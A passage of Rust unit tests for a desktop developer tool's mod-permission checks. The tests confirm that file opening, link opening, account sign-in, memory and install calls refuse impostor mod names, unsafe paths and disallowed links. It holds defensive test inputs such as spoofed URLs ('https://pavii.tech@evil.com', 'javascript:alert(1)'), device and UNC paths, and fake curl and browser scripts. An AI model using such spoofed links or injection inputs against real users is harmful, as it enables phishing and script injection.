        let page = FRAME_MODS.iter().find(|(p, _)| *p == "settings/main.js").map(|(_, b)| *b).expect("settings/main.js is embedded");
        let page = std::str::from_utf8(page).unwrap().to_ascii_lowercase();
        for gone in ["android", "apk"] {
            assert!(!page.contains(gone), "the Settings page still says {gone:?}");
        }
    }

    #[test]
    fn open_file_is_for_the_files_panel_alone() {
        std::thread::spawn(|| {
            use gpui_shell::HostArguments;
            // Even a path that does not exist: a refused caller never gets as far as looking at it.
            let missing = if cfg!(windows) { r"C:\nonexistent-h0x\video.mp4" } else { "/nonexistent-h0x/video.mp4" };
            let args = || HostArguments::new([HostValue::Str(missing.into())]);
            for name in ["", "test", "Files", "files ", "files-x", "frame-files", "frame-settings", "frame-welcome", "my-mod/files", "workspace-chrome"] {
                let host = module(Instance { name: name.into(), props: Value::Null }, 1);
                let err = host.call("openFile", &args()).expect_err(name);
                assert_eq!(err.message(), OPEN_FILE_REFUSED, "{name:?}");
            }
            let host = module(Instance { name: "files".into(), props: Value::Null }, 2);
            assert_eq!(host.call("openFile", &args()), Ok(HostValue::Str(format!("the file is not there: {missing}"))));
            assert!(host.call("openFile", &HostArguments::default()).is_err(), "no argument");
        })
        .join()
        .unwrap();
    }

    #[test]
    fn open_file_decides_like_a_terminal_click_and_only_for_local_full_paths() {
        use crate::links::Kind;
        assert_eq!(open_plan(Kind::Text, false), OpenPlan::Text);
        assert_eq!(open_plan(Kind::System, false), OpenPlan::Open);
        assert_eq!(open_plan(Kind::Reveal, false), OpenPlan::Reveal);
        for kind in [Kind::Text, Kind::System, Kind::Reveal] {
            assert_eq!(open_plan(kind, true), OpenPlan::Reveal, "Show in folder always shows");
        }
        let full = if cfg!(windows) { r"C:\Users\me\clip.mp4" } else { "/home/me/clip.mp4" };
        assert!(local_full_path(full).is_ok());
        for bad in ["", "clip.mp4", "./clip.mp4", "a\0b", r"\\server\share\clip.mp4", "//server/share/clip.mp4"] {
            assert!(local_full_path(bad).is_err(), "{bad:?}");
        }
        assert_eq!(open_file("clip.mp4", false), "needs a full path");
        let share = if cfg!(windows) { r"\\server\share\clip.mp4" } else { "//server/share/clip.mp4" };
        assert_eq!(open_file(share, false), "network paths are not opened");
    }

    // ---- 0.1.31 edge tests (#113 openFile) ----

    fn open_scratch(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("h0x-open-file-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    // A text file is answered "text" with nothing started, so these paths can be checked end to end.
    #[test]
    fn open_file_takes_full_paths_with_spaces_unicode_and_dot_dot_segments() {
        let dir = open_scratch("names");
        let sub = dir.join("sub folder");
        std::fs::create_dir_all(&sub).unwrap();
        for name in ["notes with spaces.txt", "\u{e9}t\u{e9} \u{65e5}\u{672c} \u{1f680}.md", "UPPER.TXT", "Makefile"] {
            let path = sub.join(name);
            std::fs::write(&path, "hi").unwrap();
            assert_eq!(open_file(path.to_str().unwrap(), false), "text", "{name}");
        }
        // `..` after a full path is still a full local path.
        let dotted = sub.join("..").join("sub folder").join("notes with spaces.txt");
        assert_eq!(open_file(dotted.to_str().unwrap(), false), "text");
        let gone = sub.join("..").join("nowhere").join("..").join("missing.mp4");
        assert_eq!(open_file(gone.to_str().unwrap(), false), format!("the file is not there: {}", gone.to_str().unwrap()));
        // Forward slashes on Windows, too.
        let forward = sub.join("UPPER.TXT").to_str().unwrap().replace('\\', "/");
        assert_eq!(open_file(&forward, false), "text");
        // `reveal` is only `true` itself; the host function reads it that way (a string "true" is not it).
        std::thread::spawn({
            let path = sub.join("UPPER.TXT");
            move || {
                use gpui_shell::HostArguments;
                let host = module(Instance { name: "files".into(), props: Value::Null }, 3);
                let text = HostValue::Str(path.to_str().unwrap().into());
                for options in [json!({"reveal": "true"}), json!({"reveal": 1}), json!({"reveal": null}), json!({}), json!(null), json!("reveal")] {
                    let args = HostArguments::new([text.clone(), crate::mods::to_host(&options)]);
                    assert_eq!(host.call("openFile", &args), Ok(HostValue::Str("text".into())), "{options}");
                }
                // A path that is not a string is refused before anything is looked at.
                assert!(host.call("openFile", &HostArguments::new([HostValue::Number(1.0)])).is_err());
                assert!(host.call("openFile", &HostArguments::new([HostValue::Null])).is_err());
            }
        })
        .join()
        .unwrap();
        let _ = std::fs::remove_dir_all(&dir);
    }

    // `.env` files are text whatever their case; a missing one names its path exactly as it was given
    // (spaces, forward slashes on Windows); an empty path is refused, never "not there".
    #[test]
    fn open_file_reads_env_files_as_text_and_names_a_missing_path_as_given() {
        let dir = open_scratch("env");
        let sub = dir.join("my project");
        std::fs::create_dir_all(&sub).unwrap();
        for name in ["superbase.env", "UPPER.ENV", "a.config.env"] {
            let path = sub.join(name);
            std::fs::write(&path, "A=1\n").unwrap();
            assert_eq!(open_file(path.to_str().unwrap(), false), "text", "{name}");
        }
        let missing = sub.join("gone.env");
        let given = missing.to_str().unwrap();
        assert_eq!(open_file(given, false), format!("the file is not there: {given}"));
        let forward = given.replace('\\', "/");
        assert_eq!(open_file(&forward, false), format!("the file is not there: {forward}"));
        // `reveal` does not change the answer for a missing file.
        assert_eq!(open_file(given, true), format!("the file is not there: {given}"));
        assert_eq!(open_file("", false), "needs a full path");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn open_file_refuses_relative_drive_relative_device_and_nul_paths_and_handles_very_long_ones() {
        for bad in ["~/clip.mp4", "clip.mp4", "../clip.mp4", " ", "\0", "/tmp/a\0.mp4", "C:\\a\0.mp4"] {
            let why = open_file(bad, false);
            assert!(why == "needs a full path" || why == "network paths are not opened", "{bad:?}: {why}");
        }
        #[cfg(windows)]
        {
            // Drive-relative and root-relative paths depend on the current folder: not full.
            for bad in [r"C:clip.mp4", r"\clip.mp4", "/clip.mp4"] {
                assert_eq!(open_file(bad, false), "needs a full path", "{bad}");
            }
            // Verbatim, device and UNC forms are never opened, even for a local drive.
            for bad in [r"\\?\C:\clip.mp4", r"\\.\C:\clip.mp4", r"\\?\UNC\server\share\clip.mp4", r"\\localhost\c$\clip.mp4", "//server/share/clip.mp4"] {
                assert_eq!(open_file(bad, false), "network paths are not opened", "{bad}");
            }
        }
        // Far past MAX_PATH and PATH_MAX: an answer, never a panic.
        let root = if cfg!(windows) { "C:\\" } else { "/" };
        let long = format!("{root}{}", vec!["a".repeat(200); 40].join(if cfg!(windows) { "\\" } else { "/" })) + ".mp4";
        assert_eq!(open_file(&long, false), format!("the file is not there: {long}"));
        let long_name = format!("{root}{}.mp4", "\u{e9}".repeat(5000));
        assert_eq!(open_file(&long_name, false), format!("the file is not there: {long_name}"));
    }

    #[test]
    fn open_file_opens_a_document_but_never_a_video_a_folder_a_disguised_program_or_a_trailing_dot() {
        use crate::links::{Kind, kind};
        let dir = open_scratch("plans");
        for name in ["clip.pdf", "clip.mp4", "setup.exe", "noext"] {
            std::fs::write(dir.join(name), "x").unwrap();
        }
        std::fs::write(dir.join("SETUP.EXE"), "MZ").ok();
        assert_eq!(open_plan(kind(&dir.join("clip.pdf")), false), OpenPlan::Open);
        assert_eq!(open_plan(kind(&dir.join("clip.pdf")), true), OpenPlan::Reveal);
        for name in ["clip.mp4", "setup.exe", "SETUP.EXE", "noext", "clip.mp4.", "clip.mp4 ", "clip.pdf.", "clip.pdf ", "a.txt:stream"] {
            assert_eq!(open_plan(kind(&dir.join(name)), false), OpenPlan::Reveal, "{name}");
        }
        for ext in ["mp4", "pdf"] {
            let folder = dir.join(format!("clips.{ext}"));
            std::fs::create_dir_all(&folder).unwrap();
            assert_eq!(open_plan(kind(&folder), false), OpenPlan::Reveal, "a folder named like a {ext} file is shown, not opened");
            // A link named like one that leads to a program (needs Developer Mode on Windows: skipped without).
            let link = dir.join(format!("movie.{ext}"));
            #[cfg(unix)]
            let linked = std::os::unix::fs::symlink(dir.join("setup.exe"), &link).is_ok();
            #[cfg(windows)]
            let linked = std::os::windows::fs::symlink_file(dir.join("setup.exe"), &link).is_ok();
            if linked {
                assert_eq!(kind(&link), Kind::Reveal, "{ext}");
                assert_eq!(open_plan(kind(&link), false), OpenPlan::Reveal, "{ext}: the link's target decides");
            }
            // A dangling link is not there to open.
            #[cfg(unix)]
            {
                let dangling = dir.join(format!("dangling.{ext}"));
                if std::os::unix::fs::symlink(dir.join("gone.exe"), &dangling).is_ok() {
                    assert_eq!(open_file(dangling.to_str().unwrap(), false), format!("the file is not there: {}", dangling.to_str().unwrap()));
                }
            }
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn open_link_is_settings_frame_only_and_refuses_everything_else_without_opening() {
        std::thread::spawn(|| {
            use gpui_shell::HostArguments;
            // Only refused links are ever passed here, so even a broken check opens no browser.
            let refused = || HostArguments::new([HostValue::Str("https://pavii.tech/".into())]);
            for name in ["", "test", "settings", "frame-feedback", "frame-settings-x", "Frame-Settings", "frame-settings ", "my-mod/frame-settings"] {
                let host = module(Instance { name: name.into(), props: Value::Null }, 1);
                let err = host.call("openLink", &refused()).expect_err(name);
                assert_eq!(err.message(), "opening links is frame-only", "{name:?}");
                assert!(host.call("openLink", &HostArguments::default()).is_err(), "{name:?}");
            }
            let host = module(Instance { name: "frame-settings".into(), props: Value::Null }, 2);
            for url in ["", "http://pavii.tech", "https://pavii.tech/", "https://pavii.tech@evil.com", "https://buckleson.com.evil", "javascript:alert(1)", r"C:\Users\me\evil.html"] {
                let answer = host.call("openLink", &HostArguments::new([HostValue::Str(url.into())]));
                assert_eq!(answer, Ok(HostValue::Str("that link is not allowed".into())), "{url:?}");
            }
            let objects = HostValue::Object(vec![("url".into(), HostValue::Str("https://pavii.tech".into()))]);
            let arrays = HostValue::Array(vec![HostValue::Str("https://pavii.tech".into())]);
            for arg in [HostValue::Null, HostValue::Bool(true), HostValue::Number(1.0), arrays, objects] {
                assert!(host.call("openLink", &HostArguments::new([arg.clone()])).is_err(), "{arg:?} is not a string");
            }
            assert!(host.call("openLink", &HostArguments::default()).is_err(), "no argument");
        })
        .join()
        .unwrap();
    }

    #[test]
    fn account_calls_are_refused_to_every_mod_but_the_settings_and_account_frames() {
        std::thread::spawn(|| {
            use gpui_shell::HostArguments;
            const REFUSED: &str = ACCOUNT_REFUSED;
            let uid = || HostArguments::new([HostValue::Str("u1".into())]);
            for name in [
                "",
                "test",
                "settings",
                "frame-feedback",
                "frame-settings-x",
                "Frame-Settings",
                "workspace-chrome",
                "workspace-chrome-x",
                "Workspace-Chrome",
                "frame-account-x",
                "Frame-Account",
                "frame-account ",
                "my-mod/frame-account",
                "workspace-chrome ",
                "frame-workspace-chrome",
                "my-mod/workspace-chrome",
                r"my-mod\workspace-chrome",
            ] {
                let host = module(Instance { name: name.into(), props: Value::Null }, 1);
                for function in ["account", "accountCancelSignIn", "accountSignInLink", "accountSwitch", "accountSignOut", "accountRemove"] {
                    let err = host.call(function, &uid()).expect_err(name);
                    assert_eq!(err.message(), REFUSED, "{name:?} {function}");
                    assert!(host.call(function, &HostArguments::default()).is_err(), "{name:?} {function}");
                }
                let started = host.begin("accountSignIn", &HostArguments::default()).err().map(|e| e.message().to_string());
                assert_eq!(started.as_deref(), Some(REFUSED), "{name:?}: no sign-in is started");
            }
        })
        .join()
        .unwrap();
    }

    #[test]
    fn the_shortcut_functions_are_refused_to_every_mod_but_the_settings_frame() {
        use gpui_shell::HostArguments;
        for name in ["", "test", "frame-welcome", "frame-settings-x", "Frame-Settings", "frame-settings ", "my-mod/frame-settings"] {
            let host = module(Instance { name: name.into(), props: Value::Null }, 1);
            for function in ["keysPage", "keysCheck", "keysChange"] {
                let err = host.call(function, &HostArguments::default()).expect_err(name);
                assert_eq!(err.message(), KEYS_REFUSED, "{name:?} {function}");
            }
        }
    }

    #[test]
    fn memory_is_refused_to_every_mod_but_the_settings_frame_and_is_no_command() {
        std::thread::spawn(|| {
            use gpui_shell::HostArguments;
            let refused = |name: &str, props: Value| {
                let host = module(Instance { name: name.into(), props: props.clone() }, 1);
                let err = host.call("memory", &HostArguments::default()).expect_err(name);
                assert_eq!(err.message(), MEMORY_REFUSED, "{name:?} {props}");
                for args in [vec![], vec!["remove".into()], vec!["cancel".into()], vec![HostValue::Null], vec!["forget".into(), to_host(&json!({"bank": "b"}))]] {
                    let begun = host.begin("memoryAction", &HostArguments::new(args)).err().map(|e| e.message().to_string());
                    assert_eq!(begun.as_deref(), Some(MEMORY_REFUSED), "{name:?} {props}");
                }
            };
            // The empty name is the module of whatever has no identity of its own.
            for name in [
                "",
                "test",
                "settings",
                "memory",
                "frame-account",
                "frame-welcome",
                "frame-palette",
                "frame-feedback",
                "workspace-chrome",
                "frame-settings-x",
                "frame-settings ",
                " frame-settings",
                "frame-settings\n",
                "frame-settings\0",
                "Frame-Settings",
                "frame_settings",
                "frame-setting",
                "frame-settings\u{200b}",
                "fr\u{430}me-settings",
                "frame/settings",
                "my-mod/frame-settings",
                "my-mod\\frame-settings",
                "frame-settings/main.js",
            ] {
                refused(name, Value::Null);
            }
            for props in [json!({"name": "frame-settings"}), json!({"from": "frame-settings", "frame": "settings"}), json!({"mod": "frame-settings"})] {
                refused("my-mod", props);
            }
        })
        .join()
        .unwrap();
        // `h0x-ade commands` lists these, and `h0x-ade do` finds these.
        let listing = crate::commands::listing().to_string().to_lowercase();
        assert!(!listing.contains("pavii") && !listing.contains("memoryaction"));
        for name in ["memory", "memoryAction", "memory.remove", "memory.delete-all", "memory.setup", "pavii-memory.remove"] {
            assert!(crate::commands::find(name).is_none(), "{name}");
        }
        for button in ["st-memory", "st-memory-setup", "st-memory-delete-all-yes", "st-memory-remove-yes"] {
            assert!(crate::commands::refused_outside_e2e(&format!("frame-settings.press:{button}"), false), "{button}");
        }
    }

    #[test]
    fn installing_opencode_is_refused_to_every_mod_but_the_welcome_frame() {
        std::thread::spawn(|| {
            for name in ["", "test", "welcome", "frame-welcome-x", "Frame-Welcome", "frame-welcome ", "my-mod/frame-welcome", "frame-settings", "frame-account", "workspace-chrome"] {
                let host = module(Instance { name: name.into(), props: Value::Null }, 1);
                let err = host.call("installOpenCode", &gpui_shell::HostArguments::default()).expect_err(name);
                assert_eq!(err.message(), INSTALL_REFUSED, "{name:?}");
            }
        })
        .join()
        .unwrap();
    }

    /// Look-alike names (spacing, case, separators, invisible and homoglyph characters, paths)
    /// and arguments or props that claim the frame never unlock the install.
    #[test]
    fn installing_opencode_is_refused_to_look_alike_names_and_claimed_props() {
        std::thread::spawn(|| {
            for name in [
                " frame-welcome",
                "\tframe-welcome",
                "frame-welcome\n",
                "FRAME-WELCOME",
                "frame_welcome",
                "frame welcome",
                "framewelcome",
                "frame-welcom",
                "frame-welcome\u{200b}",
                "\u{feff}frame-welcome",
                "fr\u{430}me-welcome",
                "frame\u{2010}welcome",
                "frame-welcome\0",
                "frame/welcome",
                "frame\\welcome",
                "mods/frame-welcome",
                "../frame-welcome",
                "frame-welcome.js",
                "frame-welcome/main.js",
            ] {
                let host = module(Instance { name: name.into(), props: Value::Null }, 1);
                let err = host.call("installOpenCode", &gpui_shell::HostArguments::default()).expect_err(name);
                assert_eq!(err.message(), INSTALL_REFUSED, "{name:?}");
            }
            for props in [json!({ "name": "frame-welcome" }), json!({ "from": "frame-welcome", "frame": "welcome" }), json!({ "overlay": "frame-welcome" })] {
                let host = module(Instance { name: "my-mod".into(), props: props.clone() }, 1);
                let err = host.call("installOpenCode", &gpui_shell::HostArguments::default()).expect_err("props");
                assert_eq!(err.message(), INSTALL_REFUSED, "{props}");
            }
        })
        .join()
        .unwrap();
    }

    #[test]
    fn cancelling_a_sign_in_is_allowed_to_the_settings_and_account_frames() {
        std::thread::spawn(|| {
            // cancel_sign_in bumps a shared counter that the auth tests watch.
            let _g = crate::auth::tests::SIGN_IN_TESTS.lock().unwrap_or_else(|e| e.into_inner());
            for name in ["frame-settings", "frame-account"] {
                let host = module(Instance { name: name.into(), props: Value::Null }, 1);
                let got = host.call("accountCancelSignIn", &gpui_shell::HostArguments::default());
                assert!(matches!(got, Ok(HostValue::Null)), "{name}");
            }
        })
        .join()
        .unwrap();
    }

    #[test]
    fn the_sign_in_link_answers_only_false_when_nothing_is_waiting() {
        std::thread::spawn(|| {
            use gpui_shell::HostArguments;
            let _g = crate::auth::tests::SIGN_IN_TESTS.lock().unwrap_or_else(|e| e.into_inner());
            for name in ["frame-settings", "frame-account"] {
                let host = module(Instance { name: name.into(), props: Value::Null }, 1);
                for args in [
                    HostArguments::default(),
                    HostArguments::new([HostValue::Bool(true)]),
                    HostArguments::new([HostValue::Bool(false)]),
                    HostArguments::new([HostValue::Null]),
                    HostArguments::new([HostValue::Str("true".into())]),
                    HostArguments::new([HostValue::Number(1.0)]),
                ] {
                    assert_eq!(host.call("accountSignInLink", &args), Ok(HostValue::Bool(false)), "{name}: {args:?}");
                }
            }
        })
        .join()
        .unwrap();
    }

    /// The whole of accountSignIn against a "browser" that is this test: runs itself again in a child process whose
    /// PATH holds only fake `open`, `xdg-open` and `curl` scripts, on a home of its own.
    #[cfg(unix)]
    #[test]
    fn account_sign_in_answers_cancelled_or_plain_words_and_the_link_reaches_no_answer_or_log() {
        use gpui_shell::HostArguments;
        use std::io::{Read, Write};
        use std::os::unix::fs::PermissionsExt;
        const NAME: &str = "account_sign_in_answers_cancelled_or_plain_words_and_the_link_reaches_no_answer_or_log";
        const CHILD: &str = "H0X_TEST_MODS_SIGN_IN";
        let script = |path: &Path, text: &str| {
            std::fs::write(path, format!("#!/bin/sh\n{text}\n")).unwrap();
            std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
        };
        if std::env::var_os(CHILD).is_none() {
            let home = std::env::temp_dir().join(format!("h0x-mods-sign-in-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&home);
            std::fs::create_dir_all(home.join("bin")).unwrap();
            for opener in ["open", "xdg-open"] {
                script(&home.join("bin").join(opener), "echo \"$1\" >> \"$H0X_ADE_HOME/opened\"");
            }
            // macOS is given the link on `osascript`'s input, as `open location "<link>"`.
            script(&home.join("bin/osascript"), "read -r _ _ url; url=${url#?}; echo \"${url%?}\" >> \"$H0X_ADE_HOME/opened\"");
            let out = std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", &format!("mods::tests::{NAME}"), "--nocapture", "--test-threads=1"])
                .env(CHILD, "1")
                .env("H0X_ADE_HOME", &home)
                .env("PATH", home.join("bin"))
                .output()
                .unwrap();
            let _ = std::fs::remove_dir_all(&home);
            let log = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
            assert!(out.status.success() && log.contains("1 passed"), "{log}");
            return;
        }
        let home = app_dir();
        let log = std::fs::File::create(home.join("log")).unwrap();
        tracing_subscriber::fmt().with_max_level(tracing::Level::TRACE).with_writer(std::sync::Arc::new(log)).init();
        let host = module(Instance { name: "frame-settings".into(), props: Value::Null }, 1);
        let begin = || host.begin("accountSignIn", &HostArguments::default()).unwrap_or_else(|e| panic!("{}", e.message()));
        let wait = |mut answer: std::pin::Pin<Box<dyn Future<Output = Result<HostValue, HostError>> + Send>>| {
            let mut cx = std::task::Context::from_waker(std::task::Waker::noop());
            for _ in 0..2000 {
                if let std::task::Poll::Ready(done) = answer.as_mut().poll(&mut cx) {
                    return done.unwrap_or_else(|e| panic!("{}", e.message()));
                }
                std::thread::sleep(Duration::from_millis(10));
            }
            panic!("no answer");
        };
        // The link of the attempt that just began (not `old`'s).
        let link = |old: &str| {
            for _ in 0..1000 {
                if let Some(url) = crate::auth::sign_in_link().filter(|url| url != old) {
                    return url;
                }
                std::thread::sleep(Duration::from_millis(10));
            }
            panic!("no link");
        };
        let opened = |url: &str, times: usize| {
            let seen = || std::fs::read_to_string(home.join("opened")).unwrap_or_default().lines().filter(|l| *l == url).count();
            for _ in 0..1000 {
                if seen() >= times {
                    break;
                }
                std::thread::sleep(Duration::from_millis(10));
            }
            assert_eq!(seen(), times, "the browser was given the link");
        };
        let answer_with = |url: &str, body: &str| {
            let part = |key: &str| url.split(['?', '&']).find_map(|p| p.strip_prefix(key)).unwrap().to_owned();
            let mut s = std::net::TcpStream::connect(("127.0.0.1", part("port=").parse::<u16>().unwrap())).unwrap();
            let body = format!("state={}&{body}", part("state="));
            write!(s, "POST /callback HTTP/1.1\r\nHost: x\r\nContent-Length: {}\r\n\r\n{body}", body.len()).unwrap();
            let _ = s.read_to_string(&mut String::new());
        };
        let link_call = |open: bool| host.call("accountSignInLink", &HostArguments::new([HostValue::Bool(open)]));
        let said = |s: &str| HostValue::Str(s.into());
        let mut links = vec![String::new()];

        // How the token exchange goes, and what the page is told. No `curl` at all is a network failure too.
        let refused = "read -r body; printf '%s\\n400' '{\"error\":{\"code\":400,\"message\":\"USER_DISABLED\"}}'";
        let down = "read -r body; printf '%s\\n503' '{\"error\":{\"message\":\"ada@example.test https://evil.test\"}}'";
        for (curl, want) in [(None, crate::signin::friendly("network: x")), (Some(refused), crate::signin::friendly("rejected: x")), (Some(down), crate::signin::friendly("network: x"))] {
            if let Some(curl) = curl {
                script(&home.join("bin/curl"), curl);
            }
            let answer = begin();
            let url = link(links.last().unwrap());
            opened(&url, 1);
            assert_eq!(link_call(true), Ok(HostValue::Bool(true)), "opened again");
            opened(&url, 2);
            assert_eq!(crate::auth::sign_in_link().as_ref(), Some(&url), "still the same attempt");
            assert_eq!(link_call(false), Ok(HostValue::Bool(false)), "no app here to copy with: still only a boolean");
            answer_with(&url, "refresh_token=rt");
            assert_eq!(wait(answer), said(want));
            assert_eq!(link_call(true), Ok(HostValue::Bool(false)), "over: nothing to open");
            links.push(url);
        }
        // Cancelled in the browser, in the app, and by a newer attempt.
        let answer = begin();
        links.push(link(links.last().unwrap()));
        answer_with(links.last().unwrap(), "error=cancelled");
        assert_eq!(wait(answer), said("cancelled"));
        let older = begin();
        links.push(link(links.last().unwrap()));
        let newer = begin();
        links.push(link(links.last().unwrap()));
        assert_eq!(wait(older), said("cancelled"));
        assert_eq!(crate::auth::sign_in_link().as_ref(), links.last(), "the newer link stays");
        host.call("accountCancelSignIn", &HostArguments::default()).unwrap();
        assert_eq!(wait(newer), said("cancelled"));
        assert!(crate::auth::accounts().is_empty() && crate::auth::screen_needed(), "no account, no marker");

        tracing::warn!("the log is captured");
        let log = std::fs::read_to_string(home.join("log")).unwrap();
        assert!(log.contains("the log is captured"), "{log}");
        for url in &links[1..] {
            let state = url.rsplit_once("state=").unwrap().1;
            assert!(!log.contains(state) && !log.contains("client=hyperox-desktop"), "{log}");
        }
    }

    #[test]
    fn pairing_and_the_web_panel_start_need_an_account_but_listing_and_stopping_do_not() {
        let a = |s: &str| s.split(' ').map(str::to_owned).collect::<Vec<_>>();
        let run = |tail: &str| a(&format!("run --bg --keep --no-parent --outlive-parent --name h0x-bridge-web --label h0x-bridge=web -- h0x-core {tail}"));
        for args in [
            a("bridge pair --transport telegram --json"),
            a("bridge web --json --lan"),
            a("bridge login set --user vijay --generate --json"),
            a("bridge login off --json"),
            run("bridge login set --user vijay --generate --json"),
            run("bridge web --json --tunnel --yes"),
            run("bridge pair"),
            // The start the settings page sends now, without --keep (QR-WAIT).
            a("run --bg --no-parent --outlive-parent --name h0x-bridge-web --label h0x-bridge=web -- h0x-core bridge web --json --lan"),
        ] {
            let why = pairing_gate(&args, false).expect_err(&args.join(" "));
            assert_eq!(why.message(), "Sign in to pair a phone or Telegram.", "{args:?}");
            assert!(pairing_gate(&args, true).is_ok(), "{args:?}: signed in");
        }
        for args in [
            Vec::new(),
            a("bridge ls --json"),
            a("bridge login status --json"),
            a("bridge login"),
            a("bridge unpair i1"),
            a("bridge lock"),
            a("bridge unlock"),
            a("bridge log"),
            a("bridge telegram token --file x"),
            a("kill h0x-bridge-web"),
            a("machine ls --json"),
            a("session ls pair web"),
            run("bridge telegram"),
            a("run --name bridge -- sh -c bridge web"),
        ] {
            assert!(pairing_gate(&args, false).is_ok(), "{args:?}");
        }
    }

    #[test]
    fn browser_login_set_and_off_need_an_account_whatever_the_flag_order_or_spacing() {
        let v = |s: &[&str]| s.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        for args in [
            v(&["bridge", "login", "set", "--generate", "--json", "--user", "vijay"]),
            v(&["bridge", "login", "set", "--json", "--user=vijay", "--generate"]),
            v(&["bridge", "login", "set"]),
            v(&["bridge", "login", "off"]),
            v(&["bridge", "login", "set", "--user", "", "--generate", "--json"]),
            v(&["bridge", "login", "set", "--user", "José 名", "--generate", "--json"]),
            // Odd spacing in a typed line, split on whitespace.
            "bridge   login  set --user vijay --generate".split_whitespace().map(str::to_owned).collect(),
            "run --  h0x-core bridge login off".split_whitespace().map(str::to_owned).collect(),
            v(&["run", "--", "h0x-core", "bridge", "login", "off"]),
            v(&["run", "--bg", "--name", "x", "--", "h0x-core", "bridge", "login", "set", "--user", "vijay", "--generate"]),
        ] {
            let why = pairing_gate(&args, false).expect_err(&format!("{args:?}"));
            assert_eq!(why.message(), "Sign in to pair a phone or Telegram.", "{args:?}");
            assert!(pairing_gate(&args, true).is_ok(), "{args:?}: signed in");
        }
        for args in [
            v(&["bridge", "login", "status"]),
            v(&["bridge", "login", "status", "--json"]),
            v(&["run", "--", "h0x-core", "bridge", "login", "status", "--json"]),
            v(&["bridge", "login", "SET"]),
            v(&["bridge", "logins", "set"]),
            v(&["run", "--", "h0x-core", "bridge", "login"]),
            v(&["run", "--"]),
        ] {
            assert!(pairing_gate(&args, false).is_ok(), "{args:?}");
        }
    }

    // `--json` is a global flag of the core (clap `global = true`), so these run `login set|off` there too.
    #[test]
    fn browser_login_set_and_off_need_an_account_with_the_global_json_flag_before_the_subcommand() {
        let v = |s: &[&str]| s.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        for args in [
            v(&["bridge", "login", "--json", "set", "--user", "vijay", "--generate"]),
            v(&["bridge", "--json", "login", "off"]),
            v(&["--json", "bridge", "login", "off"]),
            v(&["run", "--", "h0x-core", "bridge", "login", "--json", "off"]),
        ] {
            assert!(pairing_gate(&args, false).is_err(), "{args:?}");
        }
    }

    // On Windows `run` starts the core by its file name or full path as well.
    #[test]
    fn browser_login_set_and_off_need_an_account_when_run_names_the_core_by_a_windows_path() {
        let v = |s: &[&str]| s.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        for args in [
            v(&["run", "--", "h0x-core.exe", "bridge", "login", "off"]),
            v(&["run", "--", r"C:\Users\me\AppData\Local\h0x-core\bin\h0x-core.exe", "bridge", "login", "set", "--user", "vijay", "--generate"]),
        ] {
            assert!(pairing_gate(&args, false).is_err(), "{args:?}");
        }
    }

    #[test]
    fn every_link_on_the_info_page_is_allowed_and_none_points_to_source_repos() {
        let page = include_str!("../defaults/frame/settings/main.js");
        let start = page.find("  info(t) {").expect("the settings frame has an Info page");
        let info = &page[start..start + page[start..].find("\n  }").unwrap()];
        let links: std::collections::BTreeSet<&str> = info.split('"').filter(|s| s.contains("://")).collect();
        let expected = std::collections::BTreeSet::from(["https://pavii.tech", "https://www.pavii.tech/products/dev-tools/docs/", "https://buckleson.com"]);
        assert_eq!(links, expected, "every allowed page is linked, and nothing else");
        assert!(links.iter().all(|l| allowed_link(l)));
        assert!(!info.to_ascii_lowercase().contains("github"), "{info}");
        assert!(info.contains("openLink("), "links open through openLink");
        assert!(!info.contains("sendFeedback"), "Send feedback is not wired to sendFeedback yet");
    }

    // A build without our key: the draft for the GitHub issue as before, no log, id or note, and nothing kept to send.
    #[test]
    fn the_bug_report_form_shows_log_and_id_only_in_a_build_that_sends_and_only_to_its_own_frame() {
        use gpui_shell::HostArguments;
        const NAME: &str = "mods::tests::the_bug_report_form_shows_log_and_id_only_in_a_build_that_sends_and_only_to_its_own_frame";
        const CHILD: &str = "H0X_ADE_TEST_REPORT_FORM";
        if std::env::var_os(CHILD).is_none() {
            let home = std::env::temp_dir().join(format!("h0x-mods-report-form-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&home);
            // A core log that could be read, in the state folder of this test alone.
            let log = home.join("h0x-core").join("default");
            std::fs::create_dir_all(&log).unwrap();
            std::fs::write(log.join("core.log"), "a log line\n").unwrap();
            let out = std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", NAME, "--nocapture"])
                .env(CHILD, "1").env("H0X_ADE_HOME", &home).env("XDG_STATE_HOME", &home).env_remove("H0X_CORE_SESSION")
                .output().unwrap();
            let _ = std::fs::remove_dir_all(&home);
            let log = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
            assert!(out.status.success() && log.contains("1 passed"), "{log}");
            return;
        }
        let preview = |frame: &str, message: &str| {
            let host = module(Instance { name: frame.into(), props: Value::Null }, 1);
            let args = [HostValue::Str(message.into()), HostValue::Str("a@b.c".into()), HostValue::Number(0.), HostValue::Bool(true)];
            from_host(&host.call("feedbackPreview", &HostArguments::new(args)).unwrap())
        };
        let send = |frame: &str, body: &Value| {
            let host = module(Instance { name: frame.into(), props: Value::Null }, 1);
            let done = host.begin("sendFeedback", &HostArguments::new([to_host(body), HostValue::Array(Vec::new())]));
            done.and_then(gpui::block_on)
        };
        assert_eq!(crate::feedback::log_tail().as_deref(), Some("a log line"));
        let draft = crate::feedback::draft("words", "a@b.c", 0, "person", "other");
        assert_eq!(preview("frame-feedback", "words"), json!({ "body": draft }));
        // No message: refused before the browser would open.
        assert_eq!(send("frame-feedback", &preview("frame-feedback", "  ")["body"]), Ok(HostValue::Str("Write a message first.".into())));
        assert!(!app_dir().join("reports").exists());

        crate::analytics::TestApp::start(&app_dir(), "http://example.test");
        let direct = preview("frame-feedback", "words");
        assert_eq!((&direct["direct"], &direct["id"]), (&json!(true), &json!(crate::analytics::sent_id().unwrap())));
        // No core answers here to clean the log: it is left out, and the window says so.
